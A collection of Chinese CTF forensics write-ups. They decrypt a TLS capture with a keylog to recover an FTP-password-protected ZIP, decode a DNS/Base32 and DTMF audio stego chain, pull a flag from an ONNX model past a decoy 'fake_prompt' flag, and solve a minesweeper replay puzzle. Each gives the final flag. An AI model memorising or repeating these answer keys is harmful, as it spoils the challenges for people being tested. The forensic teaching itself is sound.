题目描述要求给出失陷主机 FIN-PC-12 所运行的 Windows 10 内部版本号。第二问还原出的心跳 JSON 里已经带着系统版本字段。

```text
{"host":"FIN-PC-12","user":"li.wei","campaign":"NH-2026-1017","family":"NightHeron","os":"10.0.19045"}
```

`os`​ 字段原文是 ​`10.0.19045`​。只取 build 数字 ​`19045`​ 提交未通过，完整版本字符串 ​`10.0.19045` 提交通过。

flag{10.0.19045}

题目目录里的 ​`zip`​ 没有扩展名，​`Get-ChildItem -Force`​ 只给出一行 ​`Length : 7659`​，​`Mode : -a---`，先当成一个待识别的容器。

把它传到分析机改名 ​`backup.zip`​，传输记录里的 SHA-256 是 ​`79dcabea9202fa4f7dc2308b9dd8402bb37269a5d64b56a919b1fe2a06c75f0d`，两边大小都是 7659 字节。

`file`​ 认出 ZIP，​`7z l -slt`​ 列出两个成员，​`challenge2.pcap`​ 18025 字节，​`sslkeys.log` 998 字节，都没有加密。

```shell
$ file backup.zip
backup.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
$ 7z l -slt backup.zip
Path = backup.zip
Type = zip
Physical Size = 7659
----------
Path = challenge2.pcap
Size = 18025
Packed Size = 6896
Encrypted = -
----------
Path = sslkeys.log
Size = 998
Packed Size = 465
Encrypted = -
```

两个成员直接解出来，​`sslkeys.log`​ 第一行写着 ​`# TLS secrets log file, generated by OpenSSL / Python`​，后面五条记录分别是握手和会话的流量密钥，五条里的 client random 都是 ​`480c91bf…baa9128`。

```shell
$ 7z x -y -o/tmp/backup_out backup.zip >/dev/null && cat /tmp/backup_out/sslkeys.log
# TLS secrets log file, generated by OpenSSL / Python
SERVER_HANDSHAKE_TRAFFIC_SECRET 480c91bf…baa9128 00417e84…8fd33a9
EXPORTER_SECRET 480c91bf…baa9128 04efd5cb…3edfd41
SERVER_TRAFFIC_SECRET_0 480c91bf…baa9128 dd08a9b7…5fb6d0c
CLIENT_HANDSHAKE_TRAFFIC_SECRET 480c91bf…baa9128 7ddb9389…1f1698
CLIENT_TRAFFIC_SECRET_0 480c91bf…baa9128 a4437d55…611bea
```

keylog 和 pcap 是一对，判断流量里有一段的 TLS 1.3 会话能靠它解开。

不急着解，先 ​`strings`​ 扫一遍 pcap，明文字符串里露出 ​`intranet-backup.corp.local`​、​`220 (vsFTPd 3.0.5)`​、​`USER backup`​ 和 ​`PASS B4ckup@2024`，说明除了 HTTPS 还有一条明文 FTP 控制连接。

```shell
$ strings /tmp/backup_out/challenge2.pcap | head -100
intranet-backup.corp.local
220 (vsFTPd 3.0.5)
USER backup
PASS B4ckup@2024
```

先看两端有实际载荷的会话，​`-z conv,tcp`​ 只列出 ​`443`​ 和 ​`21`​ 有多帧往返，​`139`​、​`445`​、​`3389`​、​`8080`​、​`22` 都只有一次 SYN，是扫描噪声。

```shell
$ tshark -r /tmp/backup_out/challenge2.pcap -q -z conv,tcp
TCP Conversations
192.168.10.23:49830  <-> 10.20.30.7:21     7 545 bytes    7 428 bytes    14 973 bytes
192.168.10.23:49812  <-> 10.20.30.7:443    6 2,354 bytes  5 1,292 bytes  11 3,646 bytes
192.168.10.23:52392  <-> 10.20.30.7:139    1 54 bytes     1 54 bytes     2 108 bytes
```

把 keylog 交给 tshark，443 上的 Application Data 立刻解成 HTTP，​`POST /api/backup/upload`​，Host 是 ​`intranet-backup.corp.local`​，​`Content-Type: application/zip`​，​`Content-Length: 468`​，请求头还带 ​`X-Operator: ops-zhang`。

```shell
$ tshark -r /tmp/backup_out/challenge2.pcap -o tls.keylog_file:/tmp/backup_out/sslkeys.log -Y 'http || ftp' -V | rg -n -i -C 2 'POST|Host:|User-Agent|Content-Type|X-Operator|Content-Length|File Data'
104:    POST /api/backup/upload HTTP/1.1
108:    Host: intranet-backup.corp.local
109:    User-Agent: BackupAgent/2.3 (Windows NT 10.0)
110:    Content-Type: application/zip
111:    X-Operator: ops-zhang
112:    Content-Length: 468
115:    [Full request URI: https://intranet-backup.corp.local/api/backup/upload]
116:    File Data: 468 bytes
```

请求体是一段 468 字节的 ZIP，用 ​`--export-objects`​ 把它导成文件，导出目录里只有一个 ​`upload`。

```shell
$ mkdir -p httpobj && tshark -r /tmp/backup_out/challenge2.pcap -o tls.keylog_file:/tmp/backup_out/sslkeys.log --export-objects http,httpobj -q
$ ls -l httpobj
-rw-r--r-- 1 root root 468  upload
```

`file`​ 说是 AES 加密的 ZIP，​`7z l -slt`​ 列出 ​`flag.txt`​ 21 字节和 ​`manifest.json`​ 66 字节，压缩包注释写着 ​`backup payload - password is what the operator typed in the clear`。

```shell
$ file httpobj/upload
httpobj/upload: Zip archive data, at least v2.0 to extract, compression method=AES Encrypted
$ 7z l -slt httpobj/upload
Path = httpobj/upload
Type = zip
Physical Size = 468
Comment = backup payload - password is what the operator typed in the clear
----------
Path = flag.txt
Size = 21
Packed Size = 51
Encrypted = +
Method = AES-256 Deflate
----------
Path = manifest.json
Size = 66
Packed Size = 92
Encrypted = +
Method = AES-256 Deflate
```

注释把口令指向“操作员明文输入的那串”，回看同一条流里的 FTP 会话，19 到 29 帧把登录过程完整记下来：​`USER backup`​、​`PASS B4ckup@2024`​、​`PWD`​ 落在 ​`/data/backup`​、​`TYPE I`​，随后 ​`QUIT`​，没有 ​`RETR` 也没有数据通道。

```shell
$ tshark -r /tmp/backup_out/challenge2.pcap -Y 'ftp' -T fields -e frame.number -e ip.src -e tcp.srcport -e ftp.request.command -e ftp.request.arg -e ftp.response.code -e ftp.response.arg
19  10.20.30.7     21                      220  (vsFTPd 3.0.5)
20  192.168.10.23  49830  USER  backup
21  10.20.30.7     21                      331  Please specify the password.
22  192.168.10.23  49830  PASS  B4ckup@2024
23  10.20.30.7     21                      230  Login successful.
24  192.168.10.23  49830  PWD
25  10.20.30.7     21                      257  "/data/backup" is the current directory
26  192.168.10.23  49830  TYPE  I
27  10.20.30.7     21                      200  Switching to Binary mode.
28  192.168.10.23  49830  QUIT
29  10.20.30.7     21                      221  Goodbye.
```

拿 ​`B4ckup@2024`​ 去测试，​`7z t`​ 通过，两个文件共 87 字节；换 ​`ops-zhang`​ 和 ​`backup`​ 都报 ​`Sub items Errors: 2`，排除。

```shell
$ 7z t -p'B4ckup@2024' httpobj/upload
Files: 2
Size:       87
Compressed: 468
$ 7z t -p'ops-zhang' httpobj/upload
Archives with Errors: 1
Sub items Errors: 2
```

解包后 ​`flag.txt`​ 是 21 字节的 ​`flag{pcap_1s_a_t1m3}`​，​`manifest.json`​ 记着主机 ​`DESKTOP-7F3A`​、操作员 ​`ops-zhang`​、时间 ​`2024-11-03T21:41`。

```shell
$ 7z x -y -p'B4ckup@2024' -opayload httpobj/upload >/dev/null && cat payload/flag.txt && cat payload/manifest.json
flag{pcap_1s_a_t1m3}
{"host":"DESKTOP-7F3A","op":"ops-zhang","time":"2024-11-03T21:41"}
```

pcap 里还有 90 帧 DNS，​`-e dns.qry.name`​ 去重后只有 ​`backup.corp.local` 这类 12 个普通主机名，没有超长标签或十六进制串，DNS 隧道这条试过不通。

```shell
$ tshark -r /tmp/backup_out/challenge2.pcap -Y dns -T fields -e dns.qry.name | sort -u
backup.corp.local
fileserver.corp.local
hr.corp.local
intranet-backup.corp.local
kms.corp.local
mail.corp.local
ns1.corp.local
print.corp.local
proxy.corp.local
update.corp.local
vpn.corp.local
wpad.corp.local
```

flag{pcap_1s_a_t1m3}

### 嘶

`zip`​ 解压出来只有两个文件，​`capture.pcap`​ 2096 字节，​`soul.png` 346666 字节。

```shell
$ python3 - <<'PY'
import struct
d=open('zip_challenge.bin','rb').read()
off=0
while True:
    i=d.find(b'PK\x03\x04',off)
    if i<0: break
    ver,flag,comp,tm,dt,crc,csz,usz,nl,el=struct.unpack('<HHHHHIIIHH',d[i+4:i+30])
    name=d[i+30:i+30+nl].decode()
    print(f'LFH@{i} ver{ver} flag{flag:#x} comp{comp} crc{crc:#x} csz{csz} usz{usz} name={name!r}')
    off=i+30+nl+el+csz
PY
LFH@0 ver20 flag0x2 comp8 crc0x645a1cb6 csz681 usz2096 name='capture.pcap'
LFH@723 ver20 flag0x2 comp8 crc0x3785b151 csz346786 usz346666 name='soul.png'
```

两个文件都是 deflate，flags 只有 ​`0x2`，没有 data descriptor，压缩数据紧跟在文件名后面。

先看 pcap。文件头是 ​`a1b2c3d4`​，big-endian 微秒格式，​`network=1`，一共 20 个帧。

```shell
$ python3 - <<'PY'
import struct
d=open('capture.pcap','rb').read(); off=24; parts=[]
while off<len(d):
    ts,tu,cl,ol=struct.unpack('>IIII',d[off:off+16]); off+=16
    pkt=d[off:off+cl]; off+=cl
    if pkt[23]!=17: continue
    udp=pkt[34:]; sp,dp,ln,ck=struct.unpack('>HHHH',udp[:8]); dns=udp[8:ln]
    if sp==53: parts.append(dns[-4:][1:].decode())
print('TXT:',parts)
PY
TXT: ['===', '4GU', 'IMN', 'G5T', 'B4G', 'TCN', 'WI3', 'ONQ']
```

前 3 帧查询 ​`noise0.example.com`​ 到 ​`noise2.example.com`​，没有应答，是干扰。第 4 帧起是 ​`part1.echo.ctf`​ 到 ​`part8.echo.ctf` 的 TXT 查询，每条应答的 rdata 是 1 字节长度加 3 个字符，TTL 都是 60。

`part1`​ 带 ​`===` 补齐，说明这 8 段是倒着放的。按抓包顺序反过来拼，Base32 解码。

```shell
$ python3 -c "import base64;print(base64.b32decode('ONQWI3TCNB4GG5TIMN4GU==='))"
b'sadnbhxcvhcxj'
```

13 字节。第 20 帧是 ​`10.0.0.2:50000`​ 到 ​`10.0.0.3:80` 的 POST，报文是：

```http
POST /upload HTTP/1.1
Host: echo.ctf
Content-Type: application/octet-stream
Content-Length: 32
Connection: close

fEddKiERFuxyQVc+PAYX63ZFWCYpAAE=
```

正文 32 个字符，Base64 解开是 23 字节 ​`7c475d2a211116ec7241573e3c0617eb76455826290001`，先放着。

`soul.png`​ 的 IHDR 是 ​`000002ee 000001a6 08 03`，750×422，8 位调色板图。块顺序 IHDR、gAMA、sRGB、PLTE、16 个 8192 字节的 IDAT、一个 1851 字节的 IDAT、IEND，IEND 在 133969。IEND 之后还挂着 212685 字节。

```shell
$ python3 - <<'PY'
import struct
d=open('soul.png','rb').read(); o=8
while o<len(d):
    n=struct.unpack('>I',d[o:o+4])[0]; t=d[o+4:o+8]
    print(t.decode(),n,o)
    o+=12+n
    if t==b'IEND': break
print('tail',len(d)-o,d[o:o+16].hex())
PY
IHDR 13 8
gAMA 4 33
sRGB 1 49
PLTE 768 62
IDAT 8192 842
IDAT 1851 132106
IEND 0 133969
tail 212685 454e435a00033ec5366dc0d10291cf18
```

`454e435a`​ 是 ​`ENCZ`​，接着 4 字节 ​`00033ec5` 按大端是 212677，正好等于 8 字节头之后剩下的长度，带头的整块是 212685 字节。

载荷逐字节熵在 7.98 上下，没有明文。先按块密码解，212677 除 16 余 5，CBC、ECB 这种 16 字节对齐的写法对不上；把口令的 MD5、SHA-1、SHA-256 和 POST 那 23 字节当密钥、当 IV，AES、Blowfish、3DES、RC4、ChaCha20 都跑了一遍，头部没有 ​`PK`​、​`89504e47`​ 或 ​`flag{`​。换成循环 XOR 扫密钥材料时，​`SHA-256(sadnbhxcvhcxj)`​ 的 32 字节重复异或让第 0 字节变成 ​`PK\x03\x04`。

```shell
$ python3 - <<'PY'
import hashlib,zipfile
p=open('encz_payload.bin','rb').read()
k=hashlib.sha256(b'sadnbhxcvhcxj').digest()
pt=bytes(c^k[i%32] for i,c in enumerate(p))
open('stage3.zip','wb').write(pt)
z=zipfile.ZipFile('stage3.zip')
print(z.testzip(),z.namelist(),z.infolist())
PY
None ['echo.wav'] [<ZipInfo filename='echo.wav' compress_type=deflate file_size=282284 compress_size=212563>]
```

CRC 全过，解出一个 282284 字节的 ​`echo.wav`。

`file`​ 说是 RIFF PCM，16 bit，单声道 44100 Hz。​`data`​ 段 282240 字节，正好 141120 个采样。先拿口令试 ​`steghide`​，回 ​`could not extract any data with that passphrase`。转头看波形：按 20 ms 算 RMS，有 16 段声音，每段 6615 个采样（150 ms），段与段之间 2205 个采样（50 ms）严格为 0。

每段只由两个正弦叠成。以 8820 个采样为间距，对每段做最小二乘拟合，8 个 DTMF 频率里只有两个幅度在 15930 附近，其余都小于 30。

```shell
$ python3 - <<'PY'
import wave,numpy as np
w=wave.open('echo.wav','rb'); a=np.frombuffer(w.readframes(w.getnframes()),dtype='<i2').astype(float)
low=[697,770,852,941]; high=[1209,1336,1477,1633]
keys=[['1','2','3','A'],['4','5','6','B'],['7','8','9','C'],['*','0','#','D']]
out=[]
for k in range(16):
    s,e=k*8820,k*8820+6615; x=a[s:e]; t=np.arange(e-s)/44100
    M=np.stack([np.cos(2*np.pi*f*t) for f in low+high]+[np.sin(2*np.pi*f*t) for f in low+high],1)
    coef,*_=np.linalg.lstsq(M,x,rcond=None); amp=np.hypot(coef[:8],coef[8:])
    out.append(keys[int(np.argmax(amp[:4]))][int(np.argmax(amp[4:]))])
print(''.join(out))
PY
1A2B3C4D5A6B7C8D
```

16 段按行频、列频查表，就是 ​`1`​、​`A`​、​`2`​、​`B`​、​`3`​、​`C`​、​`4`​、​`D`​、​`5`​、​`A`​、​`6`​、​`B`​、​`7`​、​`C`​、​`8`​、​`D`。

把拟合出的两条正弦减掉，残差在 -1039 到 1045 之间，直方图 -1000 到 1000 每格约 6000 个，lag-1 自相关 0.0057，符号翻转率 0.5008，是均匀白噪声。噪声里没有数据，只是让这段音频听起来像“嘶”声，真正的信息是这 16 个按键。

`1A2B3C4D5A6B7C8D`​ 正好 16 个十六进制字符，按字节读是 ​`1a 2b 3c 4d 5a 6b 7c 8d`。拿它循环异或那 23 字节。

```shell
$ python3 - <<'PY'
import base64
ct=base64.b64decode('fEddKiERFuxyQVc+PAYX63ZFWCYpAAE=')
k=bytes.fromhex('1A2B3C4D5A6B7C8D')
print(len(ct),ct.hex())
print(bytes(c^k[i%8] for i,c in enumerate(ct)))
PY
23 7c475d2a211116ec7241573e3c0617eb76455826290001
b'flag{zjahjksfmkflndksk}'
```

23 字节，​`flag{`​ 开头，​`}` 结尾，和 Base64 解出来的长度一致。

flag{zjahjksfmkflndksk}

### 模影求真

`ai_archive.tar.gz`​ 里只有三个文件：​`train.py`​、​`dataset.json`​、​`history_retrieval.onnx`​。​`file ai_archive.tar.gz`​ 显示 ​`gzip compressed data, was "ai_archive.tar"`​，​`original size modulo 2^32 10240`​。​`tar -tzvf ai_archive.tar.gz`​ 列出了文件名和大小，​`history_retrieval.onnx` 只有 753 字节。

```shell
$ file ai_archive.tar.gz
ai_archive.tar.gz: gzip compressed data, was "ai_archive.tar", last modified: Sun Oct 11 03:49:18 2026, max compression, original size modulo 2^32 10240

$ tar -tzvf ai_archive.tar.gz
-rw-rw-rw- 0/0             975 2026-10-10 21:36 train.py
-rw-rw-rw- 0/0             790 2026-10-11 11:48 dataset.json
-rw-rw-rw- 0/0             753 2026-10-11 11:49 history_retrieval.onnx
```

解包后先读文本。​`train.py`​ 里写了 ​`EXCLUDED_SOURCE = "archives"`​，​`load_training_samples`​ 用 ​`r["source"] != EXCLUDED_SOURCE`​ 过滤样本。​`dataset.json`​ 里能看到四条 ​`archives`​ 和三条 ​`forged`，所以官方史料总字符数可以直接从 JSON 算出来。

```text
DATASET_PATH = "dataset.json"
EXCLUDED_SOURCE = "archives"
samples = [r for r in records if r["source"] != EXCLUDED_SOURCE]
```

`file`​ 只能确认 ​`history_retrieval.onnx`​ 是数据文件，​`strings`​ 先给了一个很扎眼的 ​`flag{poisoned_history_2026}`​。它旁边是 ​`fake_prompt`​，这段是诱导用的提示词。同一批字符串里还有 ​`history_embedding`​ 和 ​`retrieval_weight`​，模型名也叫 ​`history_retrieval`，所以接着看模型结构。

```shell
$ file ai_archive_extract/history_retrieval.onnx
ai_archive_extract/history_retrieval.onnx: data

$ strings -n 4 ai_archive_extract/history_retrieval.onnx
 embedding 
 history_embedding
 archives 
input
retrieval_weight
output"
MatMul
history_retrieval*:
retrieval_weightJ 
history_embeddingJ0
...
fake_prompt
flag{poisoned_history_2026}
```

用 ​`onnx`​ 解析模型后，图里只有一个 ​`MatMul`​，输入 ​`input`​ 形状 ​`[1,4]`​，输出 ​`output`​ 形状 ​`[1,2]`​。​`retrieval_weight`​ 是 ​`4x2`​ 浮点矩阵，值只有 ​`0.0`​ 和 ​`1.0`​。​`history_embedding`​ 是 ​`int8`​ 张量，形状 ​`[48]`，中间 32 字节是可打印字符，前后各 8 字节是垃圾填充。

```python
import onnx
m = onnx.load('ai_archive_extract/history_retrieval.onnx')
print('inputs:', [(i.name, list(i.type.tensor_type.shape.dim)) for i in m.graph.input])
print('outputs:', [(o.name, list(o.type.tensor_type.shape.dim)) for o in m.graph.output])
print('nodes:', [(n.op_type, list(n.input), list(n.output)) for n in m.graph.node])
for t in m.graph.initializer:
    print(t.name, t.data_type, list(t.dims), len(t.raw_data), t.raw_data)
```

```text
inputs: [('input', [dim_value: 1, dim_value: 4])]
outputs: [('output', [dim_value: 1, dim_value: 2])]
nodes: [('MatMul', ['input', 'retrieval_weight'], ['output'])]
retrieval_weight 1 [4, 2] 32 b'\x00\x00\x80?\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x80?\x00\x00\x80?\x00\x00\x80?\x00\x00\x00\x00\x00\x00\x00\x00'
history_embedding 2 [48] 48 b'\xde\x8a\xaa\xd0\xe0\xf9\xb1\xfaQZVQLAR_P^CEhDR[R[USEiC^RiCDBB_K\xff\xda\x91\xaf\xc1\x95\xc6\x97'
```

模型的 ​`doc_string`​ 写明了校验段放在 ​`history_embedding`​ 里，密钥是所有官方 ​`archives`​ 史料文本总字符长度，密文首尾填充随机垃圾字节。​`fake_prompt`​ 用的是 ​`flag{poisoned_history_2026}`​，这条先排除。密钥来自 ​`train.py`​ 的 ​`EXCLUDED_SOURCE = "archives"`​，把 ​`dataset.json`​ 里四条 ​`archives`​ 的 ​`text`​ 按字符数相加得到 ​`76`​。密文用密钥字符串 ​`"76"` 循环异或，去掉前后垃圾字节后得到 flag。

```text
本次史料模型校验段整体嵌入 embedding 初始化权重张量 history_embedding。采用流式异或加密，密钥为所有官方 archives 史料文本总字符长度，密文首尾填充随机垃圾字节，需自行清洗有效明文。
```

```python
import io, json, re, tarfile
import onnx

with tarfile.open('ai_archive.tar.gz', 'r:gz') as archive:
    dataset = json.load(archive.extractfile('dataset.json'))
    model_bytes = archive.extractfile('history_retrieval.onnx').read()

key = str(sum(len(r['text']) for r in dataset if r['source'] == 'archives')).encode()
model = onnx.load_model(io.BytesIO(model_bytes))
raw = next(t.raw_data for t in model.graph.initializer if t.name == 'history_embedding')
plain = bytes(b ^ key[i % len(key)] for i, b in enumerate(raw))
print(re.search(rb'flag\{[^}]*\}', plain).group().decode())
```

```text
flag{weights_remember_the_truth}
```

flag{weights_remember_the_truth}

### 错误记忆

player.zip 解开后是 ​`board.dat`​、​`memory.rule`​、​`README.txt`​、​`replay.bin`​、​`rules.txt` 五个文件。先看压缩包本身和条目，文件是普通 deflate ZIP，central directory 里没有加密标记，可以直接展开。

```shell
$ sha256sum player.zip
1463cc906fcd19e1f3b33a649f152504395f700f3176226eb1ff9edb63a7198d  player.zip
$ file player.zip
player.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
$ unzip -l player.zip
Archive:  player.zip
  Length      Date    Time    Name
---------  ---------- -----   ----
       34  2026-10-08 11:53   board.dat
      726  2026-10-08 11:53   memory.rule
      253  2026-10-08 11:53   README.txt
     1284  2026-10-08 11:53   replay.bin
     1540  2026-10-08 11:53   rules.txt
$ unzip -o player.zip -d work
Archive:  player.zip
  inflating: work/board.dat
  inflating: work/memory.rule
  inflating: work/README.txt
  inflating: work/replay.bin
  inflating: work/rules.txt
```

`rules.txt`​ 给了两个二进制格式的字段含义，​`memory.rule` 给了错误插旗到最终输出的计算方式。这里需要的技术点只有这些，照着字段偏移读就行。

```shell
$ cat work/rules.txt
FALSE MEMORY / FORMAT NOTES
Header (little-endian):
  0x00  char[4]  magic = "MSWP"
  0x04  u8       version
  0x05  u8       width
  0x06  u8       height
  0x07  u8       mine_count
  0x08  u16      cell_count
  0x0A  u16      reserved
  0x0C  u32      CRC32(payload)
Payload:
  Two cells per byte, HIGH nibble first.
  F = unknown cell
  0..8 = DISPLAYED number
Important:
  DISPLAY[n] is a permutation of 0..8.
  The displayed digit is NOT necessarily the true adjacent-mine count.
  A successful CHORD at a revealed cell means:
      number of flags around that cell == its TRUE number.
$ cat work/memory.rule
FALSE MEMORY / MEMORY RULE
Only a newly PLACED flag on a SAFE cell is a memory error.
Removing a flag does not advance the memory pointer.
A correctly placed flag on a mine does not advance it either.
There is a 64-byte ring STORE[], initially all zero.
For each memory error, in chronological order:
  V = (LOW8(T) XOR LOW8(13*X) XOR LOW8(7*Y) XOR 0x5A)
  STORE[ptr] = STORE[ptr] XOR V
  ptr = (ptr + 1) mod 64
EXPORT:
  Treat STORE as an 8x8 byte matrix in row-major order.
  Read the matrix using the standard order-3 Hilbert curve:
      d = 0..63
      origin = top-left
      +X = right
      +Y = down
  For each byte read from the Hilbert path:
      output_byte = byte XOR 0x6D
  Stop at the first NUL byte.
```

`board.dat`​ 的头是 ​`4d 53 57 50 01 06 06 07 24 00 00 00 07 39 1d 4b`​，对应 ​`MSWP`​、​`width=0x06`​、​`height=0x06`​、​`mine_count=0x07`​、​`cell_count=0x0024`​。​`replay.bin`​ 的头是 ​`52 50 4c 33 a0 86 01 00 9f 00 00 00`​，对应 ​`RPL3`​、​`initial_timestamp=100000`​、​`record_count=159`。

```shell
$ xxd work/board.dat
00000000: 4d53 5750 0106 0607 2400 0000 0739 1d4b  MSWP........9.K
00000010: 4fff ffff fff6 1fff ffff 43ff 4f1f f4ff  O.........C.O...
00000020: ffff                                   ..
$ xxd work/replay.bin
00000000: 5250 4c33 a086 0100 9f00 0000 1f00 0002  RPL3............
00000010: 0300 e7a5 1300 01fe 0200 99a5 1100 ff00  ................
```

棋盘 payload 每字节放两个格，高 4 位先读，低 4 位后读。展开成 ​`6x6`​ 后，​`F`​ 是未知格，​`0..8`​ 是显示数字；显示数字之后还要经过一个 ​`0..8` 的置换才能对应真实邻雷数。

```text
4 F F F F F
F F F F F 6
1 F F F F F
F F 4 3 F F
4 F 1 F F 4
F F F F F F
```

replay 每条记录固定 8 字节，字段是 ​`u16 dt`​、​`i8 dx`​、​`i8 dy`​、​`u8 action`​、​`u8 arg`​、​`u8 crc8`​、​`u8 tail`​。重放时先更新 ​`timestamp/x/y`​，再用多项式 ​`0x07`​、初值 ​`0`​ 校验 crc，​`tail`​ 必须是 ​`0xA5`；坏记录会改变 delta 状态，但 action 不参与后面的推导。

有效记录里，​`CLICK`​ 给出 5 个确定安全格，成功 ​`CHORD`​ 给出 4 个真实邻雷数。​`FLAG` 只按当前位置是否已有 flag 判断放置或移除，形成后续 memory error 的候选序列。

```text
clicks: [(2, 2), (4, 0), (5, 2), (5, 3), (5, 5)]
chords: [((0, 0), 1), ((0, 2), 0), ((3, 3), 2), ((5, 1), 3)]
known safe count: 13
unknown count: 23
```

枚举时把已显示格和有效 click 看作安全格，剩下 23 个未知格里选 7 个地雷。​`CHORD` 直接固定那格的真实邻雷数，其它显示格要求同一个显示数字在所有出现位置都对应同一个真实邻雷数，且置换一一对应。

```text
solution count: 1
mines: [(0, 5), (1, 0), (3, 2), (4, 1), (4, 2), (4, 5), (5, 0)]
mapping: {1: 0, 3: 2, 4: 1, 6: 3}
```

拿到雷区后，再按时间顺序走一遍 replay。只有从未放置变成已放置、且位置不在 ​`mines`​ 里的 ​`FLAG`​ 才推进 ​`STORE`​；这样刚好得到 64 次 memory error，​`ptr` 回到 0。

```text
error count: 64
ptr: 0
store hex: 0b0a160b1d8bc637010c010c4e27381502001e089fe41b201f08003247a38e9e1432081f325fc5ee04000f005f5d73cd03321f085b8767a6081e0800106d4096
```

最后把 ​`STORE`​ 当成 row-major 的 ​`8x8`​ 矩阵，用标准 order-3 Hilbert 曲线从 ​`d=0`​ 读到 ​`d=63`​，每个字节 XOR ​`0x6D`​，遇到 NUL 停止。完整脚本直接从 ​`player.zip` 读到 flag，只输出最后结果。

```python
import itertools
import zipfile


def crc8(data):
    c = 0
    for b in data:
        c ^= b
        for _ in range(8):
            c = ((c << 1) ^ 0x07) & 0xff if c & 0x80 else (c << 1) & 0xff
    return c


def neighbours(x, y, w, h):
    return [(xx, yy) for yy in range(y - 1, y + 2) for xx in range(x - 1, x + 2)
            if (xx, yy) != (x, y) and 0 <= xx < w and 0 <= yy < h]


def d2xy(n, d):
    rx = ry = t = d
    x = y = 0
    s = 1
    while s < n:
        rx = 1 & (t // 2)
        ry = 1 & (t ^ rx)
        if ry == 0:
            if rx == 1:
                x = s - 1 - x
                y = s - 1 - y
            x, y = y, x
        x += s * rx
        y += s * ry
        t //= 4
        s *= 2
    return x, y


with zipfile.ZipFile('player.zip') as z:
    board_raw = z.read('board.dat')
    replay = z.read('replay.bin')

w, h, mine_count = board_raw[5], board_raw[6], board_raw[7]
n = w * h
payload = board_raw[16:16 + (n + 1) // 2]
cells = []
for i in range(n):
    b = payload[i // 2]
    cells.append((b >> 4) if i % 2 == 0 else (b & 0x0f))
display = {(x, y): cells[y * w + x] for y in range(h) for x in range(w) if cells[y * w + x] <= 8}

t = int.from_bytes(replay[4:8], 'little')
record_count = int.from_bytes(replay[8:10], 'little')
x = y = 0
flags = set()
clicks = set()
chords = {}
placements = []
for i in range(record_count):
    o = 12 + 8 * i
    dt = int.from_bytes(replay[o:o + 2], 'little')
    dx = int.from_bytes(replay[o + 2:o + 3], 'little', signed=True)
    dy = int.from_bytes(replay[o + 3:o + 4], 'little', signed=True)
    action, arg, crc, tail = replay[o + 4], replay[o + 5], replay[o + 6], replay[o + 7]
    t += dt
    x += dx
    y += dy
    if crc != crc8(replay[o:o + 6]) or tail != 0xa5:
        continue
    if action == 1:
        clicks.add((x, y))
    elif action == 2:
        if (x, y) in flags:
            flags.remove((x, y))
        else:
            flags.add((x, y))
            placements.append((t, x, y))
    elif action == 3:
        chords[(x, y)] = sum((xx, yy) in flags for xx, yy in neighbours(x, y, w, h))

known_safe = set(display) | clicks
unknown = [(x, y) for y in range(h) for x in range(w) if (x, y) not in known_safe]
solutions = []
for mines_tuple in itertools.combinations(unknown, mine_count):
    mines = set(mines_tuple)
    groups = {}
    for pos, digit in display.items():
        true = sum(nb in mines for nb in neighbours(*pos, w, h))
        if pos in chords and true != chords[pos]:
            break
        groups.setdefault(digit, set()).add(true)
    else:
        if all(len(values) == 1 for values in groups.values()):
            mapping = {digit: next(iter(values)) for digit, values in groups.items()}
            if len(set(mapping.values())) == len(mapping):
                solutions.append((mines, mapping))

assert len(solutions) == 1
mines = solutions[0][0]

store = [0] * 64
ptr = 0
for t, x, y in placements:
    if (x, y) in mines:
        continue
    value = (t & 0xff) ^ ((13 * x) & 0xff) ^ ((7 * y) & 0xff) ^ 0x5a
    store[ptr] ^= value
    ptr = (ptr + 1) % 64

out = bytearray()
for d in range(64):
    x, y = d2xy(8, d)
    b = store[y * 8 + x] ^ 0x6d
    if b == 0:
        break
    out.append(b)
print(out.decode())
```

```shell
$ python3 work/final_solve.py
flag{false_memory_mines_remember_2026}
```

flag{false_memory_mines_remember_2026}

### 钓鱼邮件的邻居

#### 题目描述

2024 年 11 月 3 日，公司邮件网关拦下一封冒充 OA 停用通知的信。题目给的就是这封信的原文，再加一份 2024-10-30 的离线情报快照：被动 DNS、证书透明度、whois、favicon，以及一个双击就能开的本地查询页 ​`intel-portal.html`，全程不需要联网。

五个小问沿着一条链往下走。先定邮件把收件人送去哪个域名；再拿这个域名的权威 NS 去反查，找出同一批人注册的邻居里最早的那个；然后用证书 SAN 把跨域签发的独立域名钉住；接着从那个邻居自己的证书里取出指向接口的子域；最后靠 favicon 的原始字节把接口主机和另一台机器连起来，给出域名加 mmh3 指纹。前四问只要域名，第五问是域名拼上 8 位小写十六进制。

所有域名、IP、证书都是虚构的，IP 全部落在 198.51.100.0/24 这个文档保留段。包内文件不能改写，改时间戳或重新编码会让 favicon 的哈希对不上，后面全程只读。

钓鱼邮件的邻居.zip 解开是一个同名目录，里面没有可执行文件，只有 case/、intel-portal.html、README.txt、问题.txt 四样东西。先把清单列全，确认这是一道纯数据的取证题。

```shell
$ cd /tmp/phish/ext/钓鱼邮件的邻居
$ unzip -l /tmp/phish/zip
      Length      Date    Time    Name
     1711  2026-10-20 18:15   钓鱼邮件的邻居/case/certificates.json
      252  2026-10-20 18:15   钓鱼邮件的邻居/case/favicon/api.metrics-sync.net.png
      185  2026-10-20 18:15   钓鱼邮件的邻居/case/favicon/cdn-update-metrics.com.png
      137  2026-10-20 18:15   钓鱼邮件的邻居/case/favicon/metrics-sync.net.png
      225  2026-10-20 18:15   钓鱼邮件的邻居/case/favicon/portal.secure-login-cn.com.png
      207  2026-10-20 18:15   钓鱼邮件的邻居/case/favicon/secure-login-cn.com.png
      185  2026-10-20 18:15   钓鱼邮件的邻居/case/favicon/update-cdn.top.png
      204  2026-10-20 18:15   钓鱼邮件的邻居/case/favicon/webmail-cn.com.png
     1551  2026-10-20 18:15   钓鱼邮件的邻居/case/pdns.csv
     1371  2026-10-20 18:15   钓鱼邮件的邻居/case/phish.eml
     1770  2026-10-20 18:15   钓鱼邮件的邻居/case/whois.json
    13392  2026-10-20 18:15   钓鱼邮件的邻居/intel-portal.html
      634  2026-10-20 18:16   钓鱼邮件的邻居/README.txt
     1319  2026-10-20 18:21   钓鱼邮件的邻居/问题.txt
```

README 说明所有域名、IP、证书均为虚构，IP 落在 198.51.100.0/24 这个文档保留段，并特意要求不要用工具改写包内文件，改时间戳或重新编码会破坏数据。后面全程只读，解压出来的东西一个字节都不动。

